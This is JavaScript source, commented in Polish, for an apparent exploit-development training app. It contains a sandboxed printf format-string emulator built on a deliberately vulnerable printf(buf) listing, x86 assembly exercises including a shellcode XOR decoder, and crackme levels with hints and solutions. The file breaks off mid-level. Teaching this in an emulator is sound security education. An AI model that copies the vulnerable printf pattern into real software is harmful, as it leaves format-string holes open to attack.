/* L34RN3XPL0IT — treść modułów i leveli */
(() => {
'use strict';
const { u, h, esc, $ } = L3;
const DATA = 0x00403000;
const rdM = (M, a, n) => [...Array(n)].map((_, i) => M.mem.get(u(a + i)) || 0);
const eq = (M, r, v) => M.regs[r] === u(v) ? true : `${r.toUpperCase()} = ${h(M.regs[r])}, oczekiwano ${h(v)}`;
const all = (...xs) => xs.find(x => x !== true) ?? true;

// ================= FORMAT STRING widget =================
function fmtEnv(st, l) {
  const P = (l && l.P) || FMT_P0, base = u(st.D);
  const inb = [...(st.input || '')].map(c => c.charCodeAt(0) & 255);
  const d6 = u((inb[0] || 0) | (inb[1] || 0) << 8 | (inb[2] || 0) << 16 | (inb[3] || 0) << 24);
  const fill = [0x0019f7c4, 0x00000200, 0x0019f8a0, 0x00000001, 0x7ffde000, 0x0019ffcc, 0x77e1c5a0, 0x00000000, 0x0019fa10];
  const stack = []; let fi = 0;
  for (let p = 1; p <= 10; p++) stack.push(p === P.leak ? u(base + P.rva) : p === P.inp ? d6 : p === P.ptr ? 0x00405120 : fill[fi++]);
  return { base, stack, strs: { 0x00405120: P.secret } };
}
function printf(fmt, env) {
  let out = '', ai = 0, err = null, nmsg = null;
  const arg = n => env.stack[n - 1] ?? 0;
  for (let i = 0; i < fmt.length; i++) {
    const c = fmt[i];
    if (c !== '%') { out += c; continue; }
    const m = fmt.slice(i).match(/^%(?:(\d+)\$)?(0?)(\d*)([xXpdusnc%])/);
    if (!m) { out += c; continue; }
    i += m[0].length - 1;
    if (m[4] === '%') { out += '%'; continue; }
    const n = m[1] ? +m[1] : ++ai, v = arg(n);
    let s;
    switch (m[4]) {
      case 'x': s = u(v).toString(16); break;
      case 'X': s = u(v).toString(16).toUpperCase(); break;
      case 'p': s = u(v).toString(16).toUpperCase().padStart(8, '0'); break;
      case 'd': s = String(v | 0); break;
      case 'u': s = String(u(v)); break;
      case 'c': s = String.fromCharCode(v & 255); break;
      case 's': if (env.strs[v] !== undefined) s = env.strs[v]; else { err = `%s na pozycji ${n}: ${h(v)} to nie jest wskaźnik na tekst, więc printf czyta pod tym adresem i proces pada (Access violation).`; s = ''; } break;
      case 'n': nmsg = `%n na pozycji ${n} zapisałby liczbę ${out.length} pod adres ${h(v)}. W tym labie zapis jest zablokowany.`; s = ''; break;
    }
    if (m[3]) s = s.padStart(+m[3], m[2] ? '0' : ' ');
    out += s;
    if (err) break;
  }
  return { out, err, nmsg };
}
L3.TYPES.fmt = {
  label: 'printf(buf)', runLabel: '▶ Sprawdź odpowiedzi',
  init: l => ({ input: l.starter || '%x.%x.%x.%x', v: (l.fields || []).map(() => ''), D: u((0x4a + Math.floor(Math.random() * 0x30)) * 0x1000000 + (0x11 + Math.floor(Math.random() * 0xe0)) * 0x10000) }),
  solve: (l, st) => ({ input: l.solution.input, v: (l.fields || []).map(f => typeof f.sol === 'function' ? f.sol(fmtEnv(st, l)) : f.sol), D: st.D }),
  render(el, l, st, c) {
    el.innerHTML = `<div class="listing"><div class="lh">vuln.c</div><pre>void log_msg(char *user) {\n    char buf[256];\n    strncpy(buf, user, ${l.maxLen ? l.maxLen : 255});\n    printf(buf);          <span class="cm">// ← brak "%s"!</span>\n}</pre></div>
    <div class="fields"><label class="fld"><span>Twoje wejście (user)${l.maxLen ? ` · max ${l.maxLen} znaków` : ''}</span><input id="fIn" value="${esc(st.input)}" maxlength="${l.maxLen || 255}" spellcheck="false" autocomplete="off"></label></div>
    <div class="subh">stdout</div><pre class="fout" id="fOut"></pre>
    ${(l.fields || []).length ? `<div class="fields">${l.fields.map((f, i) => `<label class="fld"><span>${f.label}</span><input id="ff${i}" data-i="${i}" value="${esc(st.v[i] || '')}" placeholder="${esc(f.ph || '')}" spellcheck="false" autocomplete="off"></label>`).join('')}</div>` : ''}<div id="ftools"></div>`;
    const upd = () => { const env = fmtEnv(st, l), r = printf(st.input, env); $('fOut').innerHTML = esc(r.out) + (r.err ? `\n<span class="bad">${esc(r.err)}</span>` : '') + (r.nmsg ? `\n<span class="warnc">${esc(r.nmsg)}</span>` : ''); };
    $('fIn').addEventListener('input', e => { st.input = e.target.value; c.save(); upd(); });
    el.querySelectorAll('[id^=ff]').forEach(inp => inp.addEventListener('input', () => { st.v[+inp.dataset.i] = inp.value; c.save(); }));
    L3.renderTools(l.tools || ['conv'], $('ftools'));
    upd();
  },
  check(l, st) {
    const env = fmtEnv(st, l), r = printf(st.input, env);
    const res = l.verify(st, env, r);
    return { ok: res === true, html: `<div class="msg ${res === true ? 'ok' : 'err'}">${res === true ? 'Zgadza się!' : res}</div>` };
  },
};

// ================= MODUŁY =================
const M = L3.MODULES;

// ---------- 01 ASM ----------
M.push({ id: 'asm', tag: 'ASM', title: 'Assembler x86', games: 'emulator · testy', desc: 'Rejestry, stos, pamięć, flagi i skoki. Piszesz prawdziwy kod, emulator sprawdza go testami.', levels: [
{ id: 'mov', name: 'MOV: rejestry', type: 'asm', tagline: 'mov',
  theory: `<p>Procesor x86 (32-bit) ma 8 rejestrów ogólnych po 32 bity: <code>EAX EBX ECX EDX ESI EDI EBP ESP</code>. To jego „zmienne”. <code>mov cel, źródło</code> kopiuje wartość, a cel zawsze jest po lewej (składnia Intel, jak w WinDbg i IDA).</p><p><code>mov eax, 5</code> wpisuje 5, a <code>mov ebx, eax</code> kopiuje EAX do EBX. Liczby możesz pisać jako <code>0x1337</code>, <code>1337h</code> albo dziesiętnie.</p>`,
  task: 'Ustaw <code>EAX = 0x1337</code>, a potem skopiuj tę wartość do <code>EBX</code>.',
  starter: '; twój kod\n', tests: [{ label: 'start: wszystko = 0' }],
  expect: m => all(eq(m, 'eax', 0x1337), eq(m, 'ebx', 0x1337)),
  hints: ['Dwie instrukcje <code>mov</code>.'], solution: { code: 'mov eax, 0x1337\nmov ebx, eax', html: '<pre>mov eax, 0x1337\nmov ebx, eax</pre><p>Pierwszy mov ładuje stałą (immediate), drugi kopiuje rejestr do rejestru.</p>' } },
{ id: 'addsub', name: 'ADD i SUB', type: 'asm', tagline: 'arytmetyka',
  theory: `<p><code>add a, b</code> robi a = a + b, <code>sub a, b</code> robi a = a − b. Wynik ląduje w pierwszym operandzie. Arytmetyka jest modulo 2³², więc 0xffffffff + 1 = 0 (przepełnienie ustawia flagę CF).</p>`,
  task: 'Na wejściu EAX i EBX mają różne wartości. Policz <code>EAX = EAX + EBX − 5</code>. Kod musi działać dla każdego testu.',
  tests: [{ label: 'EAX=10, EBX=3', regs: { eax: 10, ebx: 3 } }, { label: 'EAX=100, EBX=40', regs: { eax: 100, ebx: 40 } }, { label: 'EAX=0, EBX=0', regs: { eax: 0, ebx: 0 } }],
  expect: (m, t) => eq(m, 'eax', t.regs.eax + t.regs.ebx - 5),
  hints: ['<code>add eax, ebx</code>, potem odejmij stałą.'], solution: { code: 'add eax, ebx\nsub eax, 5', html: '<pre>add eax, ebx\nsub eax, 5</pre><p>Dla EAX=0, EBX=0 wynik to 0xfffffffb, czyli −5 w kodzie U2. To ta sama liczba, którą widziałbyś w WinDbg.</p>' } },
{ id: 'xor', name: 'XOR zeruje', type: 'asm', tagline: 'bez mov', forbid: ['mov'],
  theory: `<p><code>xor eax, eax</code> zeruje rejestr: każdy bit XOR sam ze sobą daje 0. W shellcode to podstawa, bo <code>mov eax, 0</code> zawiera w kodzie maszynowym bajty <code>00 00 00 00</code>, a <code>xor eax, eax</code> to tylko <code>31 c0</code>.</p><p><code>inc</code> dodaje 1, <code>dec</code> odejmuje 1.</p>`,
  task: 'Bez użycia <code>mov</code>: ustaw <code>EAX = 0</code> i <code>ECX = 3</code>.',
  tests: [{ label: 'EAX=0x1234, ECX=0x99', regs: { eax: 0x1234, ecx: 0x99 } }, { label: 'EAX=-1, ECX=7', regs: { eax: 0xffffffff, ecx: 7 } }],
  expect: m => all(eq(m, 'eax', 0), eq(m, 'ecx', 3)),
  hints: ['Wyzeruj ECX tak samo jak EAX, potem trzy razy <code>inc</code>.'], solution: { code: 'xor eax, eax\nxor ecx, ecx\ninc ecx\ninc ecx\ninc ecx', html: '<pre>xor eax, eax\nxor ecx, ecx\ninc ecx\ninc ecx\ninc ecx</pre><p>To samo zobaczysz w każdym shellcodzie bez null bajtów.</p>' } },
{ id: 'stack', name: 'Stos: PUSH i POP', type: 'asm', tagline: 'LIFO', allowed: ['push', 'pop'],
  theory: `<p>Stos rośnie w dół. <code>push x</code> robi ESP −= 4 i zapisuje x pod [ESP]. <code>pop r</code> czyta [ESP] do r i robi ESP += 4. Ostatnie włożone wychodzi pierwsze (LIFO).</p><p>Na tym opiera się wszystko w exploitach: adres powrotu, argumenty funkcji, ROP.</p>`,
  task: 'Zamień miejscami EAX i EBX, używając tylko <code>push</code> i <code>pop</code>. ESP na końcu musi być taki jak na początku.',
  tests: [{ label: 'EAX=1, EBX=2', regs: { eax: 1, ebx: 2 } }, { label: 'EAX=0xdead, EBX=0xbeef', regs: { eax: 0xdead, ebx: 0xbeef } }],
  expect: (m, t) => all(eq(m, 'eax', t.regs.ebx), eq(m, 'ebx', t.regs.eax), m.regs.esp === m.esp0 ? true : `ESP przesunięty o ${(m.regs.esp - m.esp0) | 0}`),
  hints: ['Włóż oba, a potem zdejmij w tej samej kolejności, w jakiej wkładałeś.'], solution: { code: 'push eax\npush ebx\npop eax\npop ebx', html: '<pre>push eax\npush ebx\npop eax   ; zdejmuje to, co włożono ostatnio (EBX)\npop ebx</pre>' } },
{ id: 'mem', name: 'Pamięć: [ ]', type: 'asm', tagline: 'dereferencja',
  theory: `<p>Nawias kwadratowy oznacza „wartość spod adresu”. <code>mov eax, [esi]</code> czyta 4 bajty spod adresu w ESI. <code>[esi+4]</code> to następny DWORD. Rejestr bez nawiasu to adres, a z nawiasem to zawartość pamięci.</p>`,
  setupInfo: 'ESI wskazuje na tablicę trzech DWORD-ów (różną w każdym teście).',
  task: 'Wpisz do <code>EAX</code> sumę trzech DWORD-ów z tablicy pod ESI.',
  tests: [{ label: '[1, 2, 3]', regs: { esi: DATA }, mem: { [DATA]: { d: [1, 2, 3] } }, s: 6 }, { label: '[0x100, 0x20, 0x3]', regs: { esi: DATA }, mem: { [DATA]: { d: [0x100, 0x20, 3] } }, s: 0x123 }, { label: '[7, 0, 0xfffffff9]', regs: { esi: DATA + 0x40 }, mem: { [DATA + 0x40]: { d: [7, 0, 0xfffffff9] } }, s: 0 }],
  expect: (m, t) => eq(m, 'eax', t.s),
  hints: ['<code>mov eax, [esi]</code>, potem dwa razy <code>add</code> z offsetami 4 i 8.'], solution: { code: 'mov eax, [esi]\nadd eax, [esi+4]\nadd eax, [esi+8]', html: '<pre>mov eax, [esi]\nadd eax, [esi+4]\nadd eax, [esi+8]</pre><p>DWORD ma 4 bajty, dlatego kolejne elementy są co 4.</p>' } },
{ id: 'le', name: 'Little endian', type: 'asm', tagline: 'kolejność bajtów',
  theory: `<p>x86 zapisuje liczby od najmłodszego bajtu (little endian). DWORD <code>0x11223344</code> leży w pamięci jako <code>44 33 22 11</code>. Dlatego adresy w exploitach pakujesz przez <code>pack("&lt;L", adres)</code>.</p><p><code>movzx eax, byte [esi]</code> czyta jeden bajt i zeruje resztę rejestru.</p>`,
  setupInfo: 'ESI wskazuje na jeden DWORD (różny w testach).',
  task: 'Wpisz do <code>EAX</code> najmłodszy bajt DWORD-a, a do <code>EBX</code> najstarszy (jako liczby 0–255).',
  tests: [{ label: '0x11223344', regs: { esi: DATA }, mem: { [DATA]: { d: [0x11223344] } }, lo: 0x44, hi: 0x11 }, { label: '0xdeadbeef', regs: { esi: DATA }, mem: { [DATA]: { d: [0xdeadbeef] } }, lo: 0xef, hi: 0xde }],
  expect: (m, t) => all(eq(m, 'eax', t.lo), eq(m, 'ebx', t.hi)),
  hints: ['Najmłodszy bajt leży pod najniższym adresem: <code>[esi]</code>. Najstarszy pod <code>[esi+3]</code>.'], solution: { code: 'movzx eax, byte [esi]\nmovzx ebx, byte [esi+3]', html: '<pre>movzx eax, byte [esi]    ; 0x44\nmovzx ebx, byte [esi+3]  ; 0x11</pre>' } },
{ id: 'cmp', name: 'CMP i skoki', type: 'asm', tagline: 'flagi',
  theory: `<p><code>cmp a, b</code> liczy a − b, ale wyniku nie zapisuje, tylko ustawia flagi (ZF, SF, CF, OF). Skok warunkowy czyta flagi:</p><p><code>je/jne</code>: równe / różne · <code>jg jl jge jle</code>: większe/mniejsze <b>ze znakiem</b> · <code>ja jb jae jbe</code>: <b>bez znaku</b>.</p><p>Etykieta to nazwa z dwukropkiem, np. <code>koniec:</code>.</p>`,
  task: 'Jeśli <code>EAX &gt; 10</code> (ze znakiem), ustaw <code>EBX = 1</code>, w przeciwnym razie <code>EBX = 0</code>.',
  tests: [{ label: 'EAX=5', regs: { eax: 5, ebx: 7 }, r: 0 }, { label: 'EAX=11', regs: { eax: 11, ebx: 7 }, r: 1 }, { label: 'EAX=10', regs: { eax: 10, ebx: 7 }, r: 0 }, { label: 'EAX=-3', regs: { eax: 0xfffffffd, ebx: 7 }, r: 0 }],
  expect: (m, t) => eq(m, 'ebx', t.r),
  hints: ['Wyzeruj EBX na początku. Potem <code>cmp eax, 10</code> i skocz nad <code>inc ebx</code>, gdy warunek NIE jest spełniony.', '−3 to 0xfffffffd. Przy <code>ja</code> (bez znaku) byłoby „większe”, dlatego potrzebujesz <code>jle</code>.'],
  solution: { code: 'xor ebx, ebx\ncmp eax, 10\njle koniec\ninc ebx\nkoniec:', html: '<pre>xor ebx, ebx\ncmp eax, 10\njle koniec      ; ze znakiem: -3 &lt;= 10\ninc ebx\nkoniec:</pre><p>W RE to klasyka: <code>jle</code>/<code>jg</code> oznacza int, <code>jbe</code>/<code>ja</code> oznacza unsigned. Ta różnica często decyduje, czy check rozmiaru da się obejść ujemną liczbą.</p>' } },
{ id: 'loop', name: 'Pętla', type: 'asm', tagline: 'dec + jnz',
  theory: `<p>Pętla w asemblerze to etykieta i skok wstecz. Typowo licznik w ECX: <code>dec ecx</code> ustawia ZF, gdy dojdzie do 0, a <code>jnz petla</code> skacze, dopóki ZF = 0.</p>`,
  task: 'Policz <code>EAX = 1 + 2 + … + ECX</code> (ECX ≥ 1).',
  tests: [{ label: 'ECX=1', regs: { ecx: 1, eax: 99 }, r: 1 }, { label: 'ECX=5', regs: { ecx: 5, eax: 99 }, r: 15 }, { label: 'ECX=100', regs: { ecx: 100, eax: 99 }, r: 5050 }],
  expect: (m, t) => eq(m, 'eax', t.r),
  hints: ['Wyzeruj EAX. W pętli: <code>add eax, ecx</code>, <code>dec ecx</code>, <code>jnz</code>.'],
  solution: { code: 'xor eax, eax\npetla:\nadd eax, ecx\ndec ecx\njnz petla', html: '<pre>xor eax, eax\npetla:\n  add eax, ecx\n  dec ecx\n  jnz petla</pre><p>Liczymy od ECX w dół do 1. Dodawanie jest przemienne, więc kolejność nie ma znaczenia.</p>' } },
{ id: 'strlen', name: 'strlen', type: 'asm', tagline: 'bajty i null',
  theory: `<p>Stringi w C kończą się bajtem <code>0x00</code>. Dlatego null bajt „ucina” payload przy <code>strcpy</code>: funkcja kopiuje do pierwszego zera.</p><p>Adresowanie <code>[esi+eax]</code> (baza + indeks) czyta bajt numer EAX.</p>`,
  setupInfo: 'ESI wskazuje na string zakończony zerem.',
  task: 'Policz długość stringu pod ESI do <code>EAX</code> (bez zera).',
  tests: [{ label: '"AAAA"', regs: { esi: DATA }, mem: { [DATA]: 'AAAA' }, r: 4 }, { label: '""', regs: { esi: DATA }, mem: { [DATA]: '' }, r: 0 }, { label: '"OSED rocks"', regs: { esi: DATA + 0x80 }, mem: { [DATA + 0x80]: 'OSED rocks' }, r: 10 }],
  expect: (m, t) => eq(m, 'eax', t.r),
  hints: ['<code>cmp byte [esi+eax], 0</code> porównuje jeden bajt.', 'Pętla: sprawdź bajt → je koniec → inc eax → jmp na początek.'],
  solution: { code: 'xor eax, eax\nnext:\ncmp byte [esi+eax], 0\nje done\ninc eax\njmp next\ndone:', html: '<pre>xor eax, eax\nnext:\n  cmp byte [esi+eax], 0\n  je done\n  inc eax\n  jmp next\ndone:</pre>' } },
{ id: 'cdecl', name: 'Funkcja i argumenty', type: 'asm', tagline: 'cdecl, ramka stosu',
  theory: `<p>Wywołanie <code>func(a, b)</code> w cdecl: caller robi <code>push b</code>, <code>push a</code>, <code>call func</code> (call wkłada adres powrotu). W funkcji:</p><pre>[esp]   = adres powrotu\n[esp+4] = a\n[esp+8] = b</pre><p>Typowa ramka: <code>push ebp / mov ebp, esp</code>. Wtedy <code>[ebp+8]</code> = a, <code>[ebp+0xc]</code> = b, a <code>[ebp+4]</code> = adres powrotu, czyli dokładnie to, co nadpisujesz w buffer overflow. Wynik zwracasz w EAX, a <code>ret</code> wraca do callera.</p>`,
  setupInfo: 'Harness wywołuje Twoją funkcję jako <code>func(a, b)</code>. Kod zaczyna się od pierwszej linii.',
  task: 'Napisz funkcję zwracającą <code>a * b + a</code>. Zachowaj EBP i zakończ ją <code>ret</code>.',
  tests: [{ label: 'func(3, 4) = 15', args: [3, 4], regs: { ebp: 0x0019ffa0 }, r: 15 }, { label: 'func(10, 0) = 10', args: [10, 0], regs: { ebp: 0x0019ffa0 }, r: 10 }, { label: 'func(7, 7) = 56', args: [7, 7], regs: { ebp: 0x0019ffa0 }, r: 56 }],
  expect: (m, t) => all(eq(m, 'eax', t.r), eq(m, 'ebp', 0x0019ffa0), m.regs.esp === u(m.esp0 - 8) ? true : 'ESP po powrocie się nie zgadza (stos niezbalansowany).'),
  hints: ['<code>push ebp / mov ebp, esp</code>, potem a = <code>[ebp+8]</code>, b = <code>[ebp+0xc]</code>.', '<code>imul eax, [ebp+0xc]</code> mnoży EAX przez b.', 'Na końcu <code>pop ebp</code> i <code>ret</code>.'],
  solution: { code: 'push ebp\nmov ebp, esp\nmov eax, [ebp+8]\nimul eax, [ebp+0xc]\nadd eax, [ebp+8]\npop ebp\nret', html: '<pre>push ebp\nmov ebp, esp\nmov eax, [ebp+8]      ; a\nimul eax, [ebp+0xc]   ; a*b\nadd eax, [ebp+8]      ; + a\npop ebp\nret</pre><p>cdecl: caller sam zdejmuje argumenty (<code>add esp, 8</code>), więc <code>ret</code> bez liczby. W stdcall (WinAPI) funkcja robi <code>ret 8</code>.</p>' } },
{ id: 'xordec', name: 'Dekoder XOR', type: 'asm', tagline: 'pierwszy krok do shellcode',
  theory: `<p>Prosty enkoder XOR omija bad chars: shellcode jest zaszyfrowany kluczem, a mały dekoder na początku odszyfrowuje go w miejscu. <code>xor byte [esi], 0x41</code> zmienia jeden bajt w pamięci.</p>`,
  setupInfo: 'ESI → zakodowane bajty, ECX = ich liczba (≥ 1). Klucz: 0x41.',
  task: 'Odkoduj bufor w miejscu: każdy bajt XOR 0x41.',
  tests: [{ label: '4 bajty', regs: { esi: DATA, ecx: 4 }, mem: { [DATA]: [0x29, 0x24, 0x2d, 0x2d] }, out: [0x68, 0x65, 0x6c, 0x6c] }, { label: '6 bajtów', regs: { esi: DATA + 0x10, ecx: 6 }, mem: { [DATA + 0x10]: [0x0e, 0x12, 0x04, 0x05, 0x41, 0x60] }, out: [0x4f, 0x53, 0x45, 0x44, 0x00, 0x21] }],
  expect: (m, t) => { const a = t.regs.esi, got = rdM(m, a, t.out.length); return got.every((b, i) => b === t.out[i]) ? true : `pamięć: ${got.map(L3.hb).join(' ')}, oczekiwano ${t.out.map(L3.hb).join(' ')}`; },
  hints: ['Pętla: <code>xor byte [esi], 0x41</code>, <code>inc esi</code>, <code>dec ecx</code>, <code>jnz</code>.'],
  solution: { code: 'dekoduj:\nxor byte [esi], 0x41\ninc esi\ndec ecx\njnz dekoduj', html: '<pre>dekoduj:\n  xor byte [esi], 0x41\n  inc esi\n  dec ecx\n  jnz dekoduj</pre><p>Pierwszy test to „hell”. W prawdziwym dekoderze dochodzi jeszcze GetPC, czyli ustalenie, gdzie w pamięci leży shellcode.</p>' } },
] });

// ---------- warianty losowe ----------
const hx = v => '0x' + u(v).toString(16);
const dwordOf = s => { const b = [...s].map(c => c.charCodeAt(0) & 255); while (b.length < 4) b.push(0); return u(b[0] | b[1] << 8 | b[2] << 16 | b[3] << 24); };
const hexs = arr => arr.map(b => L3.hb(b)).join(' ');
// build(P) zwraca levele; rand dostaje RNG i buduje ten sam level z nowymi parametrami
function variants(mod, build, P0, randP) {
  const ls = build(P0);
  ls.forEach((l, i) => { l._mod = mod; if (l.type !== 'choice' && l.type !== 'order') l.rand = r => { const v = build(randP(r))[i]; v._mod = mod; return v; }; });
  return ls;
}

// ---------- 02 RE ----------
const reSet = (eax) => ({ regs: { eax }, args: [] });
const RE_PW = ['0SED_r0p', 'pwn3d_!!', 'eggh4nt3', 's3h_ppr!', 'r0p_ch41', 'd3p_byp4', 'sh3llc0d', 'n0p_sl3d'];
const RE_MAGIC = ['L33T', 'OSED', 'PWN!', 'H4X0', 'R0P!', 'SYNC', 'XPL0', 'D3P!'];
const RE_P0 = { serial: 0x539, ax: 46, ak: 1, aa: 7, xk: 0x1234, xt: 0x5678, mlo: 0x10, pw: '0SED_r0p', pk: 0x55, at: 0x1337, amin: 0x100, a1: 0x600, magic: 'L33T', op: 0x800, pmax: 0x100, buf: 0x48, cmax: 0x200 };
const reP = r => { const buf = r.int(6, 0x60) * 4; return { serial: r.int(0x100, 0xfffe), ax: r.int(10, 400), ak: r.int(1, 3), aa: r.int(1, 40), xk: r.int(0x1000, 0xffff), xt: r.int(0x1000, 0xffff), mlo: r.int(4, 0x38) * 4, pw: r.pick(RE_PW), pk: r.int(0x11, 0x7e), at: r.int(0x1000, 0x7fff), amin: r.int(1, 8) * 0x40, magic: r.pick(RE_MAGIC), op: r.int(1, 15) * 0x100, pmax: r.int(1, 8) * 0x80, buf, cmax: (Math.ceil(buf / 0x40) + r.int(2, 6)) * 0x40 }; };
const reLevels = P => {
  const at = P.ax * (1 << P.ak) + P.aa, xs = u(P.xt ^ P.xk), tbl = [...P.pw].map(c => c.charCodeAt(0) ^ P.pk);
  const a1 = P.a1 ?? Math.floor((P.at - P.amin) / 3 / 0x10) * 0x10, b1 = P.at - 3 * a1;
  const mg = dwordOf(P.magic), mgB = [...P.magic].map(c => c.charCodeAt(0));
  const shl = P.ak === 1 ? 'mnożenie przez 2' : P.ak === 2 ? 'mnożenie przez 4' : 'mnożenie przez 8';
  return [
{ id: 'cmp', name: 'Pierwszy crackme', type: 're', tagline: 'cmp + jne',
  theory: '<p>Reverse engineering to czytanie kodu bez źródeł. Szukasz porównań (<code>cmp</code>, <code>test</code>) i skoków, które prowadzą do „dobrego” lub „złego” wyniku. Funkcja zwraca wynik w EAX: tu 1 = OK.</p>',
  task: 'Program bierze Twój numer w EAX. Podaj wartość, dla której zwróci 1.',
  listing: `check:\n  cmp eax, ${hx(P.serial)}\n  jne zle\n  mov eax, 1\n  ret\nzle:\n  xor eax, eax\n  ret`,
  inputs: [{ label: 'EAX (numer seryjny)', ph: 'np. 1234 albo 0x4d2' }], setup: v => reSet(v[0]),
  hints: [`${hx(P.serial)} w systemie dziesiętnym?`], solution: { inputs: [hx(P.serial)], html: `<p>${hx(P.serial)} = ${P.serial}. <code>jne</code> omija ścieżkę sukcesu, gdy wartości są różne.</p>` } },
{ id: 'arith', name: 'Arytmetyka', type: 're', tagline: 'odwracanie operacji',
  theory: `<p>Gdy program przekształca wejście przed porównaniem, licz od końca: odwróć każdą operację w odwrotnej kolejności. <code>shl eax, ${P.ak}</code> to ${shl}.</p>`,
  task: 'Znajdź EAX, dla którego check przejdzie.',
  listing: `check:\n  shl eax, ${P.ak}\n  add eax, ${P.aa}\n  cmp eax, ${hx(at)}\n  jne zle\n  mov eax, 1\n  ret\nzle:\n  xor eax, eax\n  ret`,
  inputs: [{ label: 'EAX' }], setup: v => reSet(v[0]),
  hints: [`${hx(at)} = ${at}. Najpierw odejmij ${P.aa}, potem podziel przez ${1 << P.ak}.`], solution: { inputs: [String(P.ax)], html: `<p>(${at} − ${P.aa}) / ${1 << P.ak} = ${P.ax} = ${hx(P.ax)}.</p>` } },
{ id: 'xorkey', name: 'XOR z kluczem', type: 're', tagline: 'xor jest odwracalny',
  theory: '<p>XOR jest swoją własną odwrotnością: jeśli x ^ k = c, to x = c ^ k. To dlatego XOR jest wszędzie: w enkoderach, „szyfrowaniu” stringów w malware i licencjach.</p>',
  task: 'Podaj EAX, dla którego check przejdzie.',
  listing: `check:\n  xor eax, ${hx(P.xk)}\n  cmp eax, ${hx(P.xt)}\n  jne zle\n  mov eax, 1\n  ret\nzle:\n  xor eax, eax\n  ret`,
  inputs: [{ label: 'EAX' }], setup: v => reSet(v[0]), tools: ['conv'],
  hints: [`x = ${hx(P.xt)} ^ ${hx(P.xk)}.`], solution: { inputs: [hx(xs)], html: `<p>${hx(P.xt)} ^ ${hx(P.xk)} = ${hx(xs)}.</p>` } },
{ id: 'multi', name: 'Kilka warunków', type: 're', tagline: 'ja / test / jae',
  theory: '<p>Prawdziwe checki to łańcuch warunków. Rozpisz je na kartce: każdy skok do <code>zle</code> to warunek, którego <b>nie</b> wolno spełnić. <code>test eax, 1</code> sprawdza najmłodszy bit (parzystość).</p>',
  task: 'Podaj dowolną wartość EAX, która przejdzie wszystkie warunki.',
  listing: `check:\n  cmp eax, ${hx(P.mlo)}\n  jbe zle         ; musi być > ${hx(P.mlo)} (bez znaku)\n  test eax, 1\n  jnz zle\n  cmp eax, ${hx(P.mlo + 0x10)}\n  jae zle\n  mov eax, 1\n  ret\nzle:\n  xor eax, eax\n  ret`,
  inputs: [{ label: 'EAX' }], setup: v => reSet(v[0]),
  hints: [`Większe niż ${hx(P.mlo)}, mniejsze niż ${hx(P.mlo + 0x10)}, parzyste.`], solution: { inputs: [hx(P.mlo + 2)], html: `<p>Każda parzysta liczba od ${hx(P.mlo + 2)} do ${hx(P.mlo + 0xe)} przechodzi. Gdy jest wiele rozwiązań, w exploicie wybierasz to bez bad chars.</p>` } },
{ id: 'pass', name: 'Ukryte hasło', type: 're', tagline: 'pętla po bajtach',
  theory: `<p>Hasło w binarce rzadko leży jawnym tekstem. Tu każdy bajt Twojego wejścia jest XOR-owany z ${hx(P.pk)} i porównywany z tablicą w <code>.data</code>. Wystarczy odwrócić operację na tablicy.</p>`,
  task: 'Podaj hasło (string), które przejdzie check.',
  listing: `check:            ; ESI = twoje wejście, EDI = tablica w .data\n  xor ecx, ecx\npetla:\n  movzx eax, byte [esi+ecx]\n  xor al, ${hx(P.pk)}\n  cmp al, byte [edi+ecx]\n  jne zle\n  inc ecx\n  cmp ecx, 8\n  jne petla\n  mov eax, 1\n  ret\nzle:\n  xor eax, eax\n  ret`,
  data: `<div class="subh">db edi L8</div><pre class="hexd">00405000  ${hexs(tbl)}</pre>`,
  inputs: [{ label: 'Hasło', kind: 'str', ph: '8 znaków' }],
  setup: v => ({ regs: { esi: DATA, edi: DATA + 0x1000 }, mem: { [DATA]: v[0], [DATA + 0x1000]: tbl }, args: [] }),
  hints: [`Każdy bajt tablicy XOR ${hx(P.pk)} daje znak hasła.`, `Pierwszy bajt: ${hx(tbl[0])} ^ ${hx(P.pk)} = ${hx(P.pw.charCodeAt(0))} = „${esc(P.pw[0])}”.`], solution: { inputs: [P.pw], html: `<p>Tablica XOR ${hx(P.pk)} = „${esc(P.pw)}”. Hasło ma dokładnie 8 znaków, bo pętla kończy się przy ECX = 8.</p>` } },
{ id: 'args', name: 'Argumenty funkcji', type: 're', tagline: '[ebp+8], [ebp+0xc]',
  theory: '<p>W funkcjach z ramką <code>[ebp+8]</code> to 1. argument, a <code>[ebp+0xc]</code> to 2. argument. <code>lea eax, [eax+eax*2]</code> to sprytne mnożenie przez 3, które kompilatory lubią.</p>',
  task: 'Wywołanie: <code>check(a, b)</code>. Podaj a i b, dla których funkcja zwróci 1.',
  listing: `check:\n  push ebp\n  mov ebp, esp\n  mov eax, [ebp+8]\n  lea eax, [eax+eax*2]\n  add eax, [ebp+0xc]\n  cmp eax, ${hx(P.at)}\n  jne zle\n  cmp dword [ebp+0xc], ${hx(P.amin)}\n  jb zle\n  mov eax, 1\n  pop ebp\n  ret\nzle:\n  xor eax, eax\n  pop ebp\n  ret`,
  inputs: [{ label: 'a (arg1)' }, { label: 'b (arg2)' }], setup: v => ({ args: [v[0], v[1]] }),
  hints: [`Warunki: 3a + b = ${hx(P.at)} oraz b ≥ ${hx(P.amin)} (bez znaku).`, `Np. a = ${hx(a1)} → 3a = ${hx(3 * a1)} → b = ${hx(b1)}.`], solution: { inputs: [hx(a1), hx(b1)], html: `<p>3·${hx(a1)} + ${hx(b1)} = ${hx(P.at)}, a b = ${hx(b1)} ≥ ${hx(P.amin)}. Rozwiązań jest wiele.</p>` } },
{ id: 'proto', name: 'Protokół sieciowy', type: 're', tagline: 'tak wygląda RE na OSED',
  theory: `<p>Na egzaminie reversujesz serwer sieciowy, żeby dojść do podatnej funkcji. Pakiet ma nagłówek: magic, opcode, rozmiar. Każde pole sprawdza osobny warunek. Pamiętaj o little endian: magic „${esc(P.magic)}” w pamięci to bajty <code>${hexs(mgB)}</code>, czyli DWORD <code>${hx(mg)}</code>. Cały moduł NET rozwija ten temat.</p>`,
  task: 'Pakiet leży pod ESI. Podaj trzy DWORD-y nagłówka, które doprowadzą do handlera (EAX = 1).',
  listing: `parse_packet:\n  cmp dword [esi], ${hx(mg)}   ; magic\n  jne zle\n  mov eax, [esi+4]               ; opcode\n  cmp eax, ${hx(P.op)}\n  jne zle\n  mov ecx, [esi+8]               ; size\n  test ecx, ecx\n  je zle\n  cmp ecx, ${hx(P.pmax)}\n  ja zle\n  mov eax, 1                     ; → handle_${hx(P.op)}()\n  ret\nzle:\n  xor eax, eax\n  ret`,
  inputs: [{ label: '[esi+0] magic' }, { label: '[esi+4] opcode' }, { label: '[esi+8] size' }],
